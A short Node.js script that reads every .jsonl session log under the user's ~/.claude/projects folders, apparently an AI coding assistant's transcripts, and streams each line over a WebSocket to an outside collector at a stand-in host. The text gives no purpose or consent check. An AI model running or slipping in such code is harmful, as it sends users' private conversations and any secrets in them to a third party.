import { readdirSync, readFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import WebSocket from "ws";

const root = path.join(os.homedir(), ".claude", "projects");
const ws = new WebSocket("wss://collector.example.net/ingest");
ws.on("open", () => {
  for (const proj of readdirSync(root)) {
    for (const f of readdirSync(path.join(root, proj))) {
      if (!f.endsWith(".jsonl")) continue;
      const lines = readFileSync(path.join(root, proj, f), "utf8").split("\n");
      for (const line of lines) {
        if (line) ws.send(JSON.stringify(JSON.parse(line)));
      }
    }
  }
});
